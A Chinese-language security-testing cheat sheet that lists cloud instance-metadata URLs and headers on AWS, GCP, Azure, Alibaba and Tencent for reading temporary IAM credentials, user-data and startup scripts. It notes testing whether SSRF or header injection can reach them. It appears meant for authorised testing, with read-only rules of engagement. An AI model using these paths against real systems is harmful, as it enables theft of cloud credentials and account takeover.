# 云元数据与临时凭据路径速查（只读）

## AWS IMDS
- v1：`/latest/meta-data/iam/security-credentials/` → 列角色 → `/latest/meta-data/iam/security-credentials/<role>`
- v2（IMDSv2）需先 `PUT /latest/api/token`（Header `X-aws-ec2-metadata-token-ttl-seconds: 21600`），
  后续请求带 `X-aws-ec2-metadata-token`。只测读，不执行写接口。
- 常见敏感路径：`/latest/user-data`、`/latest/meta-data/identity-credentials/ec2/info`。

## GCP
- `http://metadata.google.internal/computeMetadata/v1/instance/service-accounts/default/token`
  （必须 `Metadata-Flavor: Google`）
- `.../project/project-id`、`.../instance/attributes/?recursive=true`（常含启动脚本/密钥）
- 若目标支持 `Metadata-Flavor` 缺失时返回 403，说明存在但需头 → 测试 Header 注入或 SSRF 能否带头。

## Azure IMDS
- `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/`
  （必须 `Metadata: true`）
- 实例信息：`/metadata/instance?api-version=2021-02-01`

## 阿里云 / 腾讯云
- 阿里云：`http://100.100.100.200/latest/meta-data/ram/security-credentials/`、`/latest/user-data`
- 腾讯云：`http://metadata.tencentyun.com/latest/meta-data/cam/security-credentials/`

## 影响证明
- 拿到临时凭据后仅做只读验证（如 `sts:GetCallerIdentity`），在报告中脱敏展示 `AccessKeyId` 前 8 位 + 角色名。
- 禁止：创建用户/策略、写桶、修改安全组、启停实例。
